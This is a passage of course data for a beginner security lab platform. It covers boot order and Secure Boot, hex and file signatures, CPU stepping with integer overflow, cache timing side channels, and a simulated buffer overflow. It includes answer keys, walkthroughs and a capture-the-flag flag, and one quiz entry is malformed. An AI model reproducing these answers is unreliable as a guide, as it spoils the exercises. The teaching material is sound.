tested.",type:"simulated_state",condition:"pc.post",titleHtml:"Press power and get past the self-test",detailHtml:"Four lights on the board show which part is being tested."},{id:"usb",title:"Find out what the machine starts if you change nothing",detail:"Let the firmware screen time out.",type:"simulated_state",condition:"pc.usbboot || pc.blocked",titleHtml:"Find out what the machine starts if you change nothing",detailHtml:"Let the firmware screen time out."},{id:"fw",title:"In firmware setup, put the SSD first and turn on Secure Boot",type:"simulated_state",condition:"pc.secure && pc.first == nvme",titleHtml:"In firmware setup, put the SSD first and turn on Secure Boot"},{id:"boot",title:"Boot all the way to Mira's login screen",type:"simulated_state",condition:"pc.booted",titleHtml:"Boot all the way to Mira&#39;s login screen"}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"The CPU goes in the square socket first. The cooler sits on top of it, so it has to wait.",html:"The CPU goes in the square socket first. The cooler sits on top of it, so it has to wait."},{unlocks_after_seconds:90,cost_points:5,text:"If a light stays red, power off and look at that part. DRAM is memory, VGA is graphics, BOOT is the drive.",html:"If a light stays red, power off and look at that part. DRAM is memory, VGA is graphics, BOOT is the drive."},{unlocks_after_seconds:150,cost_points:10,text:"Power on and press Enter setup before the firmware screen times out. Drag the NVMe drive to the top, switch on Secure Boot, then choose Save and exit.",html:"Power on and press Enter setup before the firmware screen times out. Drag the NVMe drive to the top, switch on Secure Boot, then choose Save and exit."}],quiz:[{id:"q1",prompt:"Which part loses everything it holds when the power goes off?",options:["SSD","Firmware chip","Hard disk","RAM"],correct:3,explanation:"RAM needs power to remember. That is why unsaved work is lost in a power cut.",promptHtml:"Which part loses everything it holds when the power goes off?",optionsHtml:["SSD","Firmware chip","Hard disk","RAM"],explHtml:"RAM needs power to remember. That is why unsaved work is lost in a power cut."},{id:"q2",prompt:"What does Secure Boot check?",options:["That the boot loader has a trusted signature","That antivirus is up to date","That the disk is encrypted","That you typed the right password"],correct:0,explanation:"The firmware refuses to start a boot loader that is not signed by someone it trusts.",promptHtml:"What does Secure Boot check?",optionsHtml:["That the boot loader has a trusted signature","That antivirus is up to date","That the disk is encrypted","That you typed the right password"],explHtml:"The firmware refuses to start a boot loader that is not signed by someone it trusts."},{id:"q3",prompt:"Put the boot chain in order.",options:["Boot loader, firmware, login, kernel","Firmware, kernel, boot loader, login","Firmware, boot loader, kernel, services, login","Kernel, firmware, boot loader, login"],correct:2,explanation:"Each stage loads and starts the next one. Whoever controls an early stage controls everything after it.",promptHtml:"Put the boot chain in order.",optionsHtml:["Boot loader, firmware, login, kernel","Firmware, kernel, boot loader, login","Firmware, boot loader, kernel, services, login","Kernel, firmware, boot loader, login"],explHtml:"Each stage loads and starts the next one. Whoever controls an early stage controls everything after it."},{id:"q4",prompt:"Why is an unknown USB stick in the boot list a security problem?",options:["It drains the battery","It makes the CPU hotter","USB is too slow","Its code can run before the operating system and its protections"],correct:3,explanation:"Code that runs first can change everything that loads later.",promptHtml:"Why is an unknown USB stick in the boot list a security problem?",optionsHtml:["It drains the battery","It makes the CPU hotter","USB is too slow","Its code can run before the operating system and its protections"],explHtml:"Code that runs first can change everything that loads later."}],walk:`<ol>
<li>Drag the CPU to the square socket, then the cooler on top of it.</li>
<li>Drag the two memory sticks to A2 and B2.</li>
<li>Drag the SSD to the M.2 slot, the graphics card to the long PCIe slot and the power cable to the right edge.</li>
<li>Press Power on. Wait without touching anything: the machine starts the USB stick.</li>
<li>Choose Restart into setup. Drag the NVMe drive to the top, turn on Secure Boot, then Save and exit.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>What each part of a computer does, and what happens when it is missing</li>
<li>How a machine gets from the power button to the login screen</li>
<li>Why attackers care so much about the first few seconds</li>
</ul>
<h2>The parts</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Job</th>
<th>Think of it as</th>
</tr>
</thead>
<tbody><tr>
<td><strong>CPU</strong></td>
<td>Runs instructions, billions each second</td>
<td>The cook</td>
</tr>
<tr>
<td><strong>RAM</strong></td>
<td>Holds what is being worked on now</td>
<td>The worktop</td>
</tr>
<tr>
<td><strong>SSD</strong></td>
<td>Keeps files when the power is off</td>
<td>The pantry</td>
</tr>
<tr>
<td><strong>GPU</strong></td>
<td>Draws the screen, and does huge amounts of simple maths at once</td>
<td>A hundred helpers chopping onions</td>
</tr>
<tr>
<td><strong>Motherboard</strong></td>
<td>Connects everything</td>
<td>The kitchen itself</td>
</tr>
<tr>
<td><strong>Power supply</strong></td>
<td>Feeds steady low voltage to every part</td>
<td>The gas and electricity</td>
</tr>
<tr>
<td><strong>Cooler</strong></td>
<td>Moves heat away from the CPU</td>
<td>The open window</td>
</tr>
</tbody></table></div>
<p>Two memory sticks in matching slots work side by side. That is <strong>dual channel</strong>, and it roughly doubles how fast data can move between RAM and the CPU.</p>
<h2>From power button to login</h2>
<ol>
<li><strong>POST.</strong> The power-on self-test. A small program on the motherboard, the <strong>firmware</strong> (also called UEFI or, on old machines, BIOS), checks that each part answers.</li>
<li><strong>Boot device.</strong> The firmware walks down its <strong>boot order</strong> until it finds something it can start.</li>
<li><strong>Boot loader.</strong> A small program on the drive that finds the operating system and loads its kernel.</li>
<li><strong>Kernel.</strong> The core of the operating system. It takes control of the hardware.</li>
<li><strong>Services, then login.</strong> The kernel starts the first process. That process starts all the others.</li>
</ol>
<h2>Why this matters for security</h2>
<p>Each stage trusts the one before it. Code that runs early can hide from everything that runs later. Attackers call this a <strong>bootkit</strong>.</p>
<p><strong>Secure Boot</strong> breaks the chain for them: the firmware only starts a boot loader with a signature it trusts. <strong>Boot order</strong> matters too. If USB comes first, anyone with a stick and a minute alone with the machine can start their own system on it.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/193/final" target="_blank" rel="noopener noreferrer">NIST SP 800-193: Platform Firmware Resiliency Guidelines</a></li>
<li><a href="https://attack.mitre.org/techniques/T1542/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1542: Pre-OS Boot</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"02-bits-and-bytes",title:"Read raw bytes",summary:"Flip bits, read hex, and catch a program pretending to be a PDF.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["binary","hex","ascii","file-signatures"],objectives:["Convert between binary decimal hex and text","Read a hex dump","Identify a file by its signature instead of its name"],standards:{mitre_attack:["T1036.008","T1204.002"],nist:["SP 800-86"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["bits","hex","files","editor"],open:["bits"]},checks:[{id:"s",title:"Use the switches to make the letter S",detail:"In ASCII, S is number 83.",type:"simulated_state",condition:"bits.value == 83 && bits.flips >= 1",titleHtml:"Use the switches to make the letter S",detailHtml:"In ASCII, S is number 83."},{id:"max",title:"Find the biggest number one byte can hold",detail:"Turn every switch on.",type:"answer_submitted",prompt:"Biggest value",accept:["255"],titleHtml:"Find the biggest number one byte can hold",detailHtml:"Turn every switch on."},{id:"hexq",title:"Work out what hex 2F is in decimal",detail:"Check it in the Byte Workbench.",type:"answer_submitted",prompt:"2F in decimal",accept:["47"],titleHtml:"Work out what hex 2F is in decimal",detailHtml:"Check it in the Byte Workbench."},{id:"pdf",title:"Open the crane manual in the Hex Viewer and select its first 4 bytes",detail:"Drag across the bytes. The file is in Downloads.",type:"simulated_state",condition:"hex.head:manual-berth-crane.pdf",titleHtml:"Open the crane manual in the Hex Viewer and select its first 4 bytes",detailHtml:"Drag across the bytes. The file is in Downloads."},{id:"fake",title:"One file in Downloads is a program in disguise. Mark it as suspicious",detail:"Compare the first bytes with the signature table. Mark only that one.",type:"simulated_state",condition:"hex.flagged == invoice-4471.pdf",titleHtml:"One file in Downloads is a program in disguise. Mark it as suspicious",detailHtml:"Compare the first bytes with the signature table. Mark only that one."},{id:"flag",title:"Find the flag hidden inside that file",detail:"It starts with SHELLSCHOOL. The Find box searches text.",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Find the flag hidden inside that file",detailHtml:"It starts with SHELLSCHOOL. The Find box searches text."},{id:"le",title:"Read a number stored backwards: what is 39 05 as a little-endian number?",detail:"The smallest byte comes first. Swap the bytes and convert.",type:"answer_submitted",prompt:"Decimal value",accept:["1337","1,337"],titleHtml:"Read a number stored backwards: what is 39 05 as a little-endian number?",detailHtml:"The smallest byte comes first. Swap the bytes and convert."}],flags:[{id:"flag-1",value:"SHELLSCHOOL{names_lie_bytes_dont}",points:100,awarded_for:"Reading the strings inside a disguised program"}],hints:[{unlocks_after_seconds:40,cost_points:5,text:"83 is 64 + 16 + 2 + 1. Turn on exactly those four switches.",html:"83 is 64 + 16 + 2 + 1. Turn on exactly those four switches."},{unlocks_after_seconds:90,cost_points:5,text:"A real PDF starts with 25 50 44 46, which reads as %PDF. A Windows program starts with 4D 5A, which reads as MZ.",html:"A real PDF starts with 25 50 44 46, which reads as %PDF. A Windows program starts with 4D 5A, which reads as MZ."},{unlocks_after_seconds:150,cost_points:10,text:"Open invoice-4471.pdf. It starts with MZ. Press Mark as suspicious, then type SHELLSCHOOL in the Find box and press Enter.",html:"Open invoice-4471.pdf. It starts with MZ. Press Mark as suspicious, then type SHELLSCHOOL in the Find box and press Enter."}],quiz:[{id:"q1",prompt:"Why do people write bytes in hexadecimal?",options:["Two hex digits always match exactly one byte","It uses less memory","Computers think in base 16","It is encrypted"],correct:0,explanation:"One hex digit stands for four bits, so every byte is exactly two digits.",promptHtml:"Why do people write bytes in hexadecimal?",optionsHtml:["Two hex digits always match exactly one byte","It uses less memory","Computers think in base 16","It is encrypted"],explHtml:"One hex digit stands for four bits, so every byte is exactly two digits."},{id:"q2",prompt:"A file is called holiday.jpg and starts with 4D 5A. What is it?",options:["A Windows program with a misleading name","A JPEG with a rare header","A broken picture","A ZIP archive"],correct:0,explanation:"The name is only a label. The first bytes show what the file really is.",promptHtml:"A file is called holiday.jpg and starts with 4D 5A. What is it?",optionsHtml:["A Windows program with a misleading name","A JPEG with a rare header","A broken picture","A ZIP archive"],explHtml:"The name is only a label. The first bytes show what the file really is."},{id:"q3",prompt:"What is binary 0100 0001 in hex?",options:["14","81","65","41"],correct:3,explanation:"0100 is 4 and 0001 is 1, so 41. It is also the letter A.",promptHtml:"What is binary 0100 0001 in hex?",optionsHtml:["14","81","65","41"],explHtml:"0100 is 4 and 0001 is 1, so 41. It is also the letter A."},{id:"q4",prompt:"Is text written in Base64 or hex protected from readers?",options:["Only hex is","Only Base64 is","No, anyone can turn it back","Yes, both are encryption"],correct:2,explanation:"Encoding changes how data looks. Encryption needs a key.",promptHtml:"Is text written in Base64 or hex protected from readers?",optionsHtml:["Only hex is","Only Base64 is","No, anyone can turn it back","Yes, both are encryption"],explHtml:"Encoding changes how data looks. Encryption needs a key."}],walk:`<ol>
<li>In the Byte Workbench, turn on 64, 16, 2 and 1.</li>
<li>Turn on every switch: 255. Type 2F in the Hexadecimal box: 47.</li>
<li>Open the Hex Viewer, choose manual-berth-crane.pdf and drag over the first four bytes.</li>
<li>Choose invoice-4471.pdf. It starts with 4D 5A. Press Mark as suspicious.</li>
<li>Type SHELLSCHOOL in the Find box, press Enter, and copy the text you find.</li>
<li>39 05 backwards is 0x0539, which is 1,337.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How eight switches can be a number, a letter or part of a program</li>
<li>How to read a hex dump</li>
<li>How to tell what a file really is, whatever its name says</li>
</ul>
<h2>Bits and bytes</h2>
<p>A <strong>bit</strong> is one switch: 0 or 1. Eight of them make a <strong>byte</strong>. Each switch is worth twice the one to its right:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>128</th>
<th>64</th>
<th>32</th>
<th>16</th>
<th>8</th>
<th>4</th>
<th>2</th>
<th>1</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>1</td>
<td>0</td>
<td>1</td>
<td>0</td>
<td>0</td>
<td>1</td>
<td>1</td>
</tr>
</tbody></table></div>
<p>Add up the ones that are on: 64 + 16 + 2 + 1 = 83. In <strong>ASCII</strong>, the table that gives letters a number, 83 is the letter S.</p>
<h2>Hexadecimal</h2>
<p>Long rows of 0 and 1 are hard to read, so people group them in fours. Each group of four becomes one <strong>hex digit</strong>: 0 to 9, then A to F for 10 to 15.</p>
<p><code>0101 0011</code> becomes <code>53</code>. Two hex digits are always exactly one byte. You will often see <code>0x</code> in front, like <code>0x53</code>. It only means &quot;this is hex&quot;.</p>
<h2>Sizes</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Bytes</th>
</tr>
</thead>
<tbody><tr>
<td>1 KB</td>
<td>1,000</td>
</tr>
<tr>
<td>1 KiB</td>
<td>1,024</td>
</tr>
<tr>
<td>1 MB / 1 MiB</td>
<td>1,000,000 / 1,048,576</td>
</tr>
<tr>
<td>1 GB / 1 GiB</td>
<td>1,000,000,000 / 1,073,741,824</td>
</tr>
</tbody></table></div>
<p>Disk makers use the first kind and many programs show the second, so a &quot;1 TB&quot; drive shows up as about 931 GB.</p>
<h2>Little-endian</h2>
<p>Most computers store the <strong>smallest byte first</strong>. The number 1,337 is <code>0x0539</code>, but in memory you see <code>39 05</code>. When you read a dump, take multi-byte numbers from right to left.</p>
<h2>File signatures</h2>
<p>Programs do not trust file names, and neither should you. Most formats start with fixed bytes, called a <strong>signature</strong> or magic number: <code>%PDF</code> for a PDF, <code>FF D8 FF</code> for a JPEG, <code>MZ</code> for a Windows program.</p>
<p>Attackers rename programs so they look like invoices. This is called <strong>masquerading</strong>. One look at the first bytes gives them away.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/techniques/T1036/008/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1036.008: Masquerade File Type</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc4648" target="_blank" rel="noopener noreferrer">RFC 4648: Base16, Base32 and Base64</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"03-inside-the-cpu",title:"Step through a CPU",summary:"Run a program one tick at a time, fix a bug in it, then make a number overflow.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["cpu","assembly","registers","integer-overflow"],objectives:["Explain fetch decode and execute","Follow registers flags and the program counter","Explain an integer overflow"],standards:{cwe:["CWE-190","CWE-191"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["cpu"],open:["cpu"]},checks:[{id:"cycle",title:"Press Step three times to complete one fetch, decode, execute cycle",type:"simulated_state",condition:"cpu.stepped",titleHtml:"Press Step three times to complete one fetch, decode, execute cycle"},{id:"sum",title:"Run sum.asm to the end. What does it show?",type:"answer_submitted",prompt:"Number on the display",accept:["15"],titleHtml:"Run sum.asm to the end. What does it show?"},{id:"bytes",title:"Memory holds the program itself. What are its first two bytes?",detail:"Reset, then look at the start of memory. Write them as hex, like 1A 2B.",type:"answer_submitted",prompt:"First two bytes",accept:["10 00","1000","0x10 0x00"],titleHtml:"Memory holds the program itself. What are its first two bytes?",detailHtml:"Reset, then look at the start of memory. Write them as hex, like 1A 2B."},{id:"fix",title:"Fix checkout.asm so it shows 42",detail:"Change one instruction. Keep the price and the delivery cost as they are.",type:"simulated_state",condition:"cpu.fixed",titleHtml:"Fix checkout.asm so it shows 42",detailHtml:"Change one instruction. Keep the price and the delivery cost as they are."},{id:"wrap",title:"In wallet.asm, add 60 coins instead of 50",detail:"A byte cannot hold 260. Watch what happens to the wallet.",type:"simulated_state",condition:"cpu.wrapped",titleHtml:"In wallet.asm, add 60 coins instead of 50",detailHtml:"A byte cannot hold 260. Watch what happens to the wallet."},{id:"left",title:"How many coins does the wallet show now?",type:"answer_submitted",prompt:"Coins",accept:["4"],titleHtml:"How many coins does the wallet show now?"}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"Press Reset before you run a program again. The speed slider makes Run faster.",html:"Press Reset before you run a program again. The speed slider makes Run faster."},{unlocks_after_seconds:90,cost_points:5,text:"The price plus delivery should be added. Look at the third instruction in checkout.asm.",html:"The price plus delivery should be added. Look at the third instruction in checkout.asm."},{unlocks_after_seconds:150,cost_points:10,text:"Change SUB A, B to ADD A, B. In wallet.asm change ADD A, 50 to ADD A, 60, then run it: 260 minus 256 leaves 4.",html:"Change SUB A, B to ADD A, B. In wallet.asm change ADD A, 50 to ADD A, 60, then run it: 260 minus 256 leaves 4."}],quiz:[{id:"q1",prompt:"What does the program counter hold?",options:["The result of the last sum","The address of the next instruction","How many programs are open","The clock speed"],correct:1,explanation:"Whoever controls the program counter controls what runs next. Many exploits aim for exactly that.",promptHtml:"What does the program counter hold?",optionsHtml:["The result of the last sum","The address of the next instruction","How many programs are open","The clock speed"],explHtml:"Whoever controls the program counter controls what runs next. Many exploits aim for exactly that."},{id:"q2",prompt:"A one-byte counter holds 255. You add 1. What does it hold?",options:["255","The program always stops","0","256"],correct:2,explanation:"It wraps round to zero. The CPU turns on a flag but carries on.",promptHtml:"A one-byte counter holds 255. You add 1. What does it hold?",optionsHtml:["255","The program always stops","0","256"],explHtml:"It wraps round to zero. The CPU turns on a flag but carries on."},{id:"q3",prompt:"How does the CPU tell instructions and data apart in memory?",options:["Instructions are encrypted","By colour","Data is stored backwards","It cannot. Both are bytes"],correct:3,explanation:"If data ends up where the program counter points","the CPU will try to run it. Modern systems mark data pages as not executable to stop this.":null,promptHtml:"How does the CPU tell instructions and data apart in memory?",optionsHtml:["Instructions are encrypted","By colour","Data is stored backwards","It cannot. Both are bytes"],explHtml:"If data ends up where the program counter points"},{id:"q4",prompt:"Why does JNZ jump back in the loop?",options:["Because register A is zero","Because of the carry flag","Because the last result was not zero","It always jumps"],correct:2,explanation:"The subtraction sets the zero flag. JNZ looks at that flag.",promptHtml:"Why does JNZ jump back in the loop?",optionsHtml:["Because register A is zero","Because of the carry flag","Because the last result was not zero","It always jumps"],explHtml:"The subtraction sets the zero flag. JNZ looks at that flag."}],walk:`<ol>
<li>Press Step three times and read each message.</li>
<li>Press Run. The display shows 15.</li>
<li>Press Reset. The first two bytes in memory are 10 00, which is MOV A, 0.</li>
<li>Open checkout.asm. Change <code>SUB A, B</code> to <code>ADD A, B</code>, then Run.</li>
<li>Open wallet.asm. Change 50 to 60, then Run. The wallet shows 4.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>The three-step cycle behind every program ever written</li>
<li>What registers, flags and the program counter are for</li>
<li>How a number can go up and end up smaller</li>
</ul>
<h2>Fetch, decode, execute</h2>
<p>A CPU does only three things, over and over:</p>
<ol>
<li><strong>Fetch.</strong> Read the instruction at the address in the <strong>program counter</strong>.</li>
<li><strong>Decode.</strong> Work out what the bytes mean.</li>
<li><strong>Execute.</strong> Do it: add two numbers, copy a value, or jump somewhere else.</li>
</ol>
<p>A real CPU at 4 GHz has 4,000,000,000 clock ticks a second, and overlaps the steps of many instructions at once. That is called a <strong>pipeline</strong>. The idea is the same as in the lab.</p>
<h2>The pieces</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Piece</th>
<th>What it does</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Registers</strong></td>
<td>A few tiny, very fast boxes inside the CPU. Ours are A, B, C and D</td>
</tr>
<tr>
<td><strong>ALU</strong></td>
<td>The arithmetic and logic unit. It adds, subtracts and compares</td>
</tr>
<tr>
<td><strong>Flags</strong></td>
<td>One-bit notes about the last result, like &quot;it was zero&quot; or &quot;it did not fit&quot;</td>
</tr>
<tr>
<td><strong>Control unit</strong></td>
<td>Reads instructions and tells the other parts what to do</td>
</tr>
</tbody></table></div>
<h2>Languages</h2>
<p>The bytes in memory are <strong>machine code</strong>. <strong>Assembly</strong> is the same thing with names people can read: one line, one instruction. Languages like C and Rust are <strong>compiled</strong> into machine code before they run. Python is <strong>interpreted</strong>: another program reads it and acts on it.</p>
<p>Reverse engineers and exploit developers read assembly because it is what the machine really does.</p>
<h2>Integer overflow</h2>
<p>Our registers hold one byte, 0 to 255. Add 60 to 200 and the answer needs a ninth bit that is not there. The CPU keeps the lowest eight bits and turns on the <strong>carry flag</strong>. The program carries on with the wrong number.</p>
<p>Real programs have had this bug in prices, sizes and balances. If a size check uses a number that wrapped round, the check passes and the copy that follows is far too big.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://cwe.mitre.org/data/definitions/190.html" target="_blank" rel="noopener noreferrer">CWE-190: Integer Overflow or Wraparound</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"04-memory-speed",title:"The race to feed the CPU",summary:"Sort storage by speed, then watch a cache turn slow code into fast code.",track:"core",difficulty:"beginner",estimated_minutes:15,tags:["cache","latency","performance","side-channels"],objectives:["Order registers cache RAM and disks by speed","Explain cache hits and misses","Say why timing can leak secrets"],standards:{cwe:["CWE-1420","CWE-208"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["cache"],open:["cache"]},checks:[{id:"sort",title:"Drag the eight kinds of storage into order, fastest first",type:"simulated_state",condition:"cache.sorted",titleHtml:"Drag the eight kinds of storage into order, fastest first"},{id:"row",title:"In the cache simulator, read the data row by row",type:"simulated_state",condition:"cache.row",titleHtml:"In the cache simulator, read the data row by row"},{id:"rowq",title:"What hit rate did that give?",type:"answer_submitted",prompt:"Hit rate in percent",accept:["75","75%"],titleHtml:"What hit rate did that give?"},{id:"col",title:"Now read the same data column by column",type:"simulated_state",condition:"cache.col >= 0",titleHtml:"Now read the same data column by column"},{id:"best",title:"Find a pattern with a hit rate above 90%",type:"simulated_state",condition:"cache.small > 90",titleHtml:"Find a pattern with a hit rate above 90%"},{id:"why",title:"RAM takes 80 ns and L1 cache takes 1 ns. How many times faster is L1?",type:"answer_submitted",prompt:"Times faster",accept:["80","80x","80 times"],titleHtml:"RAM takes 80 ns and L1 cache takes 1 ns. How many times faster is L1?"}],flags:[],hints:[{unlocks_after_seconds:30,cost_points:5,text:"Inside the core comes first: registers, then L1, L2, L3. After that RAM, then the drives, then the network.",html:"Inside the core comes first: registers, then L1, L2, L3. After that RAM, then the drives, then the network."},{unlocks_after_seconds:80,cost_points:5,text:"A cache works best when you use the same small set of data again and again.",html:"A cache works best when you use the same small set of data again and again."}],quiz:[{id:"q1",prompt:"Why is RAM not simply made as fast as L1 cache?",options:["Fast memory is expensive, power hungry and has to be small and close to the core","Nobody tried","It would be illegal","RAM is faster already"],correct:0,explanation:"So computers use a little fast memory and a lot of slower memory.",promptHtml:"Why is RAM not simply made as fast as L1 cache?",optionsHtml:["Fast memory is expensive, power hungry and has to be small and close to the core","Nobody tried","It would be illegal","RAM is faster already"],explHtml:"So computers use a little fast memory and a lot of slower memory."},{id:"q2",prompt:"What is a cache line?",options:["The small block that is always moved together","A line of code","A queue of programs","A cable on the board"],correct:0,explanation:"On most CPUs it is 64 bytes. Ask for one byte and its neighbours come too.",promptHtml:"What is a cache line?",optionsHtml:["The small block that is always moved together","A line of code","A queue of programs","A cable on the board"],explHtml:"On most CPUs it is 64 bytes. Ask for one byte and its neighbours come too."},{id:"q3",prompt:"How can a cache leak a secret?",options:["An attacker can time a read and learn whether someone else used that data","It stores passwords as text files","It prints it on the screen","It cannot"],correct:0,explanation:"Fast means it was cached. That is a timing side channel. Spectre and Meltdown used this idea.",promptHtml:"How can a cache leak a secret?",optionsHtml:["An attacker can time a read and learn whether someone else used that data","It stores passwords as text files","It prints it on the screen","It cannot"],explHtml:"Fast means it was cached. That is a timing side channel. Spectre and Meltdown used this idea."}],walk:`<ol>
<li>Order: CPU register, L1, L2, L3, RAM, NVMe SSD, Hard disk, Server on another continent.</li>
<li>Open the Cache simulator tab and press Row by row. It ends at 75%.</li>
<li>Press Column by column. It ends at 0%.</li>
<li>Press A small area, 8 times over. It ends at 97%.</li>
<li>80 divided by 1 is 80.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How far away data really is, in time</li>
<li>Why the same work can take four times as long</li>
<li>How timing can give away a secret</li>
</ul>
<h2>The memory hierarchy</h2>
<p>A modern core can add two numbers in under a nanosecond. RAM needs about 80. If the CPU waited for RAM every time, it would spend almost all its life waiting.</p>
<p>So there are layers. Each one is bigger, cheaper and slower than the one before:</p>
<p><strong>registers → L1 → L2 → L3 → RAM → SSD → hard disk → network</strong></p>
<h2>Hits, misses and lines</h2>
<p>When the CPU needs a byte it looks in the cache first.</p>
<ul>
<li><strong>Hit:</strong> it is there. About 1 ns.</li>
<li><strong>Miss:</strong> it is not. Go to RAM, and bring back a whole <strong>line</strong> of neighbouring bytes, because programs often want the next one too.</li>
</ul>
<p>When the cache is full, something has to go. A common rule is <strong>least recently used</strong>: throw out whatever has been untouched the longest.</p>
<h2>Locality</h2>
<p>Fast programs keep to nearby data (<strong>spatial locality</strong>) and reuse it (<strong>temporal locality</strong>). In the simulator, reading by row uses every number in each line. Reading by column jumps to a new line every time, and by the time you return, the line is gone.</p>
<h2>The security side</h2>
<p>Time is information. If reading an address is fast, someone used it recently. In 2018 the <strong>Spectre</strong> and <strong>Meltdown</strong> attacks combined that with a CPU habit called <strong>speculative execution</strong>, guessing ahead to save time, and read memory they should never have seen. Defending against them cost speed everywhere.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://cwe.mitre.org/data/definitions/1420.html" target="_blank" rel="noopener noreferrer">CWE-1420: Exposure of Sensitive Information during Transient Execution</a></li>
<li><a href="https://meltdownattack.com/" target="_blank" rel="noopener noreferrer">Meltdown and Spectre</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"05-memory-and-addresses",title:"Memory, addresses and a famous bug",summary:"Read raw memory, translate an address by hand, and become admin by typing too much.",track:"core",difficulty:"intermediate",estimated_minutes:25,tags:["memory","virtual-memory","paging","buffer-overflow"],objectives:["Read variables from raw memory","Translate a virtual address with a page table","Explain and fix a buffer overflow"],standards:{cwe:["CWE-121","CWE-120","CWE-242"],mitre_attack:["T1203"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["memory","bits"],open:["memory"]},checks:[{id:"name",title:"Find the variable called score in raw memory",detail:"Click its bytes.",type:"simulated_state",condition:"mem.var == score",titleHtml:"Find the variable called score in raw memory",detailHtml:"Click its bytes."},{id:"score",title:"What number is stored there?",detail:"Little-endian. The Byte Workbench can help.",type:"answer_submitted",prompt:"Score",accept:["1337","1,337"],titleHtml:"What number is stored there?",detailHtml:"Little-endian. The Byte Workbench can help."},{id:"page",title:"Find the page table row for the address 0x00403A10",type:"simulated_state",condition:"mem.row",titleHtml:"Find the page table row for the address 0x00403A10"},{id:"phys",title:"Work out the physical address",type:"simulated_state",condition:"mem.translated",titleHtml:"Work out the physical address"},{id:"over",title:"Sign in as admin without a password",detail:"The program never checks how long your name is.",type:"simulated_state",condition:"mem.overflow",titleHtml:"Sign in as admin without a password",detailHtml:"The program never checks how long your name is."},{id:"crash",title:"Type an even longer name and crash the program",type:"simulated_state",condition:"mem.crash",titleHtml:"Type an even longer name and crash the program"},{id:"safe",title:"Switch to the safe version and show that the same trick fails",detail:"Use a name of more than 16 letters.",type:"simulated_state",condition:"mem.fixed",titleHtml:"Switch to the safe version and show that the same trick fails",detailHtml:"Use a name of more than 16 letters."}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"39 05 00 00 read from right to left is 00 00 05 39, or 0x0539.",html:"39 05 00 00 read from right to left is 00 00 05 39, or 0x0539."},{unlocks_after_seconds:90,cost_points:5,text:"The last three hex digits are the offset, A10. The rest is the page, 00403. Look that up and glue the offset back on: 0x001F2 and A10.",html:"The last three hex digits are the offset, A10. The rest is the page, 00403. Look that up and glue the offset back on: 0x001F2 and A10."},{unlocks_after_seconds:150,cost_points:10,text:"The name has room for 16 bytes. Type exactly 17 to 20 letters and press Sign in. With more than 20 you also overwrite the return address, and the program crashes.",html:"The name has room for 16 bytes. Type exactly 17 to 20 letters and press Sign in. With more than 20 you also overwrite the return address, and the program crashes."}],quiz:[{id:"q1",prompt:"What makes a buffer overflow possible?",options:["Using hexadecimal","A slow CPU","Too little RAM","Copying data without checking that it fits"],correct:3,explanation:"The extra bytes do not vanish. They land on whatever is next in memory.",promptHtml:"What makes a buffer overflow possible?",optionsHtml:["Using hexadecimal","A slow CPU","Too little RAM","Copying data without checking that it fits"],explHtml:"The extra bytes do not vanish. They land on whatever is next in memory."},{id:"q2",prompt:"Two programs both use the address 0x00403000. What happens?",options:["They overwrite each other","The computer stops","The second one waits","Each has its own page table so they reach different places in RAM"],correct:3,explanation:"Virtual memory keeps programs apart. It is one of the most important protections in the system.",promptHtml:"Two programs both use the address 0x00403000. What happens?",optionsHtml:["They overwrite each other","The computer stops","The second one waits","Each has its own page table so they reach different places in RAM"],explHtml:"Virtual memory keeps programs apart. It is one of the most important protections in the system."},{id:"q3",prompt:"What is a page fault?",options:["A broken memory stick","A printing error","A virus","The page is not in RAM right now so the kernel steps in"],correct:3,explanation:"The kernel loads the page and the program carries on. If the page is not allowed at all the program is stopped.",promptHtml:"What is a page fault?",optionsHtml:["A broken memory stick","A printing error","A virus","The page is not in RAM right now so the kernel steps in"],explHtml:"The kernel loads the page and the program carries on. If the page is not allowed at all the program is stopped."},{id:"q4",prompt:"Why do attackers aim for the return address?",options:["It decides where the CPU goes next","It holds the password","It is easy to read","It is the biggest value"],correct:0,explanation:"Control the return address and you control what the program runs next.",promptHtml:"Why do attackers aim for the return address?",optionsHtml:["It decides where the CPU goes next","It holds the password","It is easy to read","It is the biggest value"],explHtml:"Control the return address and you control what the program runs next."}],walk:`<ol>
<li>Click the bytes 39 05 00 00. The score is 0x0539, or 1,337.</li>
<li>On the Address translation tab, click the row for page 00403. Type 0x001F2A10 and press Check.</li>
<li>On the Buffer overflow tab, type 18 letters and press Sign in.</li>
<li>Type 24 letters and press Sign in: it crashes.</li>
<li>Turn on the safe version and try the long name again.</li>
</ol>
